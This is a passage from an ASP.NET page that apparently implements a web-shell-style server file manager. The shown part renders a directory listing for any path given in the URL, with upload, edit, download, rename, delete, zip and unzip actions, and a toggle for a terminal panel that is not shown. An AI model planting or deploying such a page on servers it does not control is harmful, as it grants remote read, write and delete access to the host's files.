                        <th style="width:100px;">Attrs</th>
                        <th style="width:220px;">Actions</th>
                    </tr>
                </thead>
                <tbody>
                <%
                    DirectoryInfo currentDirInfo = new DirectoryInfo(CurrentPath);
                    DirectoryInfo[] subDirs = new DirectoryInfo[0];
                    FileInfo[] files = new FileInfo[0];
                    string listError = "";

                    try {
                        subDirs = currentDirInfo.GetDirectories();
                        files = currentDirInfo.GetFiles();
                    } catch (Exception ex) {
                        listError = ex.Message;
                    }

                    if (!string.IsNullOrEmpty(listError)) {
                %>
                    <tr><td colspan="6" style="color:#fca5a5;">Access Error: <%= HttpUtility.HtmlEncode(listError) %></td></tr>
                <% } %>

                <!-- FOLDERS -->
                <% foreach (DirectoryInfo dir in subDirs) { %>
                    <tr class="file-row" data-name="<%= HttpUtility.HtmlEncode(dir.Name.ToLowerInvariant()) %>">
                        <td><input type="checkbox" class="row-chk" name="selected_items" value="<%= HttpUtility.HtmlEncode(dir.FullName) %>" onchange="updateBulkBar()" /></td>
                        <td>
                            <div class="item-name">
                                <span>📁</span>
                                <a class="folder-link" href="?path=<%= HttpUtility.UrlEncode(dir.FullName) %>"><%= HttpUtility.HtmlEncode(dir.Name) %></a>
                            </div>
                        </td>
                        <td class="mono">&lt;DIR&gt;</td>
                        <td class="mono"><%= dir.LastWriteTime.ToString("yyyy-MM-dd HH:mm") %></td>
                        <td><span class="attr-badge"><%= HttpUtility.HtmlEncode(dir.Attributes.ToString()) %></span></td>
                        <td>
                            <div class="actions-cell">
                                <button type="button" class="btn btn-sm" onclick="openRename('<%= HttpUtility.JavaScriptStringEncode(dir.FullName) %>', '<%= HttpUtility.JavaScriptStringEncode(dir.Name) %>')">Rename</button>
                                <button type="button" class="btn btn-sm btn-danger" onclick="deleteSingle('<%= HttpUtility.JavaScriptStringEncode(dir.FullName) %>', '<%= HttpUtility.JavaScriptStringEncode(dir.Name) %>')">Del</button>
                            </div>
                        </td>
                    </tr>
                <% } %>

                <!-- FILES -->
                <% foreach (FileInfo file in files) {
                       bool isZip = file.Extension.Equals(".zip", StringComparison.OrdinalIgnoreCase);
                       bool isImg = IsImageFile(file.Extension);
                %>
                    <tr class="file-row" data-name="<%= HttpUtility.HtmlEncode(file.Name.ToLowerInvariant()) %>">
                        <td><input type="checkbox" class="row-chk" name="selected_items" value="<%= HttpUtility.HtmlEncode(file.FullName) %>" onchange="updateBulkBar()" /></td>
                        <td>
                            <div class="item-name">
                                <span><%= isZip ? "📦" : (isImg ? "🖼️" : "📄") %></span>
                                <a href="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>&edit=<%= HttpUtility.UrlEncode(file.FullName) %>"><%= HttpUtility.HtmlEncode(file.Name) %></a>
                            </div>
                        </td>
                        <td class="mono"><%= FormatSize(file.Length) %></td>
                        <td class="mono"><%= file.LastWriteTime.ToString("yyyy-MM-dd HH:mm") %></td>
                        <td><span class="attr-badge"><%= HttpUtility.HtmlEncode(file.Attributes.ToString()) %></span></td>
                        <td>
                            <div class="actions-cell">
                                <% if (isImg) { %>
                                    <button type="button" class="btn btn-sm" onclick="openPreview('?view=<%= HttpUtility.UrlEncode(file.FullName) %>', '<%= HttpUtility.JavaScriptStringEncode(file.Name) %>')">View</button>
                                <% } %>
                                <a class="btn btn-sm" href="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>&edit=<%= HttpUtility.UrlEncode(file.FullName) %>">Edit</a>
                                <a class="btn btn-sm" href="?dl=<%= HttpUtility.UrlEncode(file.FullName) %>">DL</a>
                                <% if (isZip) { %>
                                    <button type="button" class="btn btn-sm" onclick="unzipFile('<%= HttpUtility.JavaScriptStringEncode(file.FullName) %>')">Unzip</button>
                                <% } %>
                                <button type="button" class="btn btn-sm" onclick="openRename('<%= HttpUtility.JavaScriptStringEncode(file.FullName) %>', '<%= HttpUtility.JavaScriptStringEncode(file.Name) %>')">Ren</button>
                                <button type="button" class="btn btn-sm btn-danger" onclick="deleteSingle('<%= HttpUtility.JavaScriptStringEncode(file.FullName) %>', '<%= HttpUtility.JavaScriptStringEncode(file.Name) %>')">Del</button>
                            </div>
                        </td>
                    </tr>
                <% } %>

                <% if (subDirs.Length == 0 && files.Length == 0 && string.IsNullOrEmpty(listError)) { %>
                    <tr><td colspan="6" style="text-align:center; color:var(--muted); padding:24px;">Empty directory</td></tr>
                <% } %>
                </tbody>
            </table>
        </div>
    </form>

    <!-- HIDDEN SINGLE-ITEM ACTION FORM -->
    <form id="singleActionForm" method="post" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>" style="display:none;">
        <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
        <input type="hidden" id="singleAction" name="action" value="" />
        <input type="hidden" id="singleTarget" name="target_path" value="" />
    </form>

    <!-- UPLOAD MODAL -->
    <div id="uploadModal" class="modal-backdrop">
        <div class="modal">
            <h3>Upload Files</h3>
            <form method="post" enctype="multipart/form-data" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>">
                <input type="hidden" name="action" value="upload" />
                <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
                <input type="file" name="files" multiple style="width:100%; padding:12px; background:var(--bg); border:1px dashed var(--border); border-radius:6px; color:var(--text);" required />
                <div class="modal-footer">
                    <button type="button" class="btn" onclick="closeModal('uploadModal')">Cancel</button>
                    <button type="submit" class="btn btn-primary">Upload</button>
                </div>
            </form>
        </div>
    </div>

    <!-- NEW FOLDER MODAL -->
    <div id="folderModal" class="modal-backdrop">
        <div class="modal">
            <h3>Create New Folder</h3>
            <form method="post" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>">
                <input type="hidden" name="action" value="new_folder" />
                <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
                <input type="text" name="item_name" class="path-input" style="width:100%;" placeholder="Folder name..." required />
                <div class="modal-footer">
                    <button type="button" class="btn" onclick="closeModal('folderModal')">Cancel</button>
                    <button type="submit" class="btn btn-primary">Create</button>
                </div>
            </form>
        </div>
    </div>

    <!-- NEW FILE MODAL -->
    <div id="fileModal" class="modal-backdrop">
        <div class="modal">
            <h3>Create New Blank File</h3>
            <form method="post" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>">
                <input type="hidden" name="action" value="new_file" />
                <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
                <input type="text" name="item_name" class="path-input" style="width:100%;" placeholder="e.g., notes.txt or config.json..." required />
                <div class="modal-footer">
                    <button type="button" class="btn" onclick="closeModal('fileModal')">Cancel</button>
                    <button type="submit" class="btn btn-primary">Create</button>
                </div>
            </form>
        </div>
    </div>

    <!-- RENAME MODAL -->
    <div id="renameModal" class="modal-backdrop">
        <div class="modal">
            <h3>Rename Item</h3>
            <form method="post" action="?path=<%= HttpUtility.UrlEncode(CurrentPath) %>">
                <input type="hidden" name="action" value="rename" />
                <input type="hidden" name="current_path" value="<%= HttpUtility.HtmlEncode(CurrentPath) %>" />
                <input type="hidden" id="renameTargetInput" name="target_path" value="" />
                <input type="text" id="renameNewNameInput" name="new_name" class="path-input" style="width:100%;" required />
                <div class="modal-footer">
                    <button type="button" class="btn" onclick="closeModal('renameModal')">Cancel</button>
                    <button type="submit" class="btn btn-primary">Rename</button>
                </div>
            </form>
        </div>
    </div>

    <!-- IMAGE PREVIEW MODAL -->
    <div id="previewModal" class="modal-backdrop" onclick="closeModal('previewModal')">
        <div class="modal" style="max-width:800px;" onclick="event.stopPropagation()">
            <div class="panel-header">
                <strong id="previewTitle">Preview</strong>
                <button type="button" class="btn btn-sm" onclick="closeModal('previewModal')">Close</button>
            </div>
            <img id="previewImg" class="preview-img" src="" alt="Preview" />
        </div>
    </div>

<% } %>
</div>

<script>
    function openModal(id) {
        document.getElementById(id).classList.add('open');
        var inp = document.querySelector('#' + id + ' input[type="text"]');
        if (inp) setTimeout(function() { inp.focus(); }, 50);
    }
    function closeModal(id) {
        document.getElementById(id).classList.remove('open');
    }
    function toggleTerminal() {
        var el = document.getElementById('terminalPanel');
        if (el) el.style.display = (el.style.display === 'none') ? 'block' : 'none';
    }
    function openRename(fullPath, currentName) {
        document.getElementById('renameTargetInput').value = fullPath;
        document.getElementById('renameNewNameInput').value = currentName;
        openModal('renameModal');
    }
    function openPreview(url, name) {
        document.getElementById('previewTitle').textContent = name;
        document.getElementById('previewImg').src = url;
        openModal('previewModal');
    }
    function deleteSingle(fullPath, name) {
        if (confirm('Delete "' + name + '" permanently?')) {
            document.getElementById('singleAction').value = 'delete_single';
            document.getElementById('singleTarget').value = fullPath;
            document.getElementById('singleActionForm').submit();
        }
    }
    function unzipFile(fullPath) {
        document.getElementById('singleAction').value = 'unzip';
        document.getElementById('singleTarget').value = fullPath;
        document.getElementById('singleActionForm').submit();
    }
    function toggleAll(master) {
        var boxes = document.querySelectorAll('.row-chk');
        for (var i = 0; i < boxes.length; i++) {
            if (boxes[i].closest('tr').style.display !== 'none') {
                boxes[i].checked = master.checked;
            }
        }
        updateBulkBar();
    }
    function updateBulkBar() {
        var checked = document.querySelectorAll('.row-chk:checked').length;
        document.getElementById('selectedCount').textContent = checked;
        var bar = document.getElementById('bulkBar');
        if (checked > 0) bar.classList.add('active');
        else bar.classList.remove('active');
    }
    function submitBulk(action) {
        document.getElementById('bulkActionInput').value = action;
        document.getElementById('bulkForm').submit();
    }
    function promptZip() {
        var name = prompt('Enter archive filename:', 'archive.zip');
        if (name) {
            document.getElementById('bulkZipNameInput').value = name;
            submitBulk('bulk_zip');
        }
    }
    function confirmBulkDelete() {
        var count = document.querySelectorAll('.row-chk:checked').length;
        if (confirm('Delete ' + count + ' selected item(s) permanently?')) {
            submitBulk('bulk_delete');
        }
    }
    function filterTable() {
        var q = document.getElementById('filterInput').value.toLowerCase();
        var rows = document.querySelectorAll('.file-row');
        for (var i = 0; i < rows.length; i++) {
            var name = rows[i].getAttribute('data-name');
            rows[i].style.display = (name.indexOf(q) !== -1) ? '' : 'none';
        }
    }
    // Ctrl+S shortcut in inline editor
    var editor = document.getElementById('codeEditor');
    if (editor) {
        editor.addEventListener('keydown', function(e) {
            if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 's') {
                e.preventDefault();
                document.getElementById('saveEditorBtn').click();
            }
        });
    }
</script>
</body>
</html>
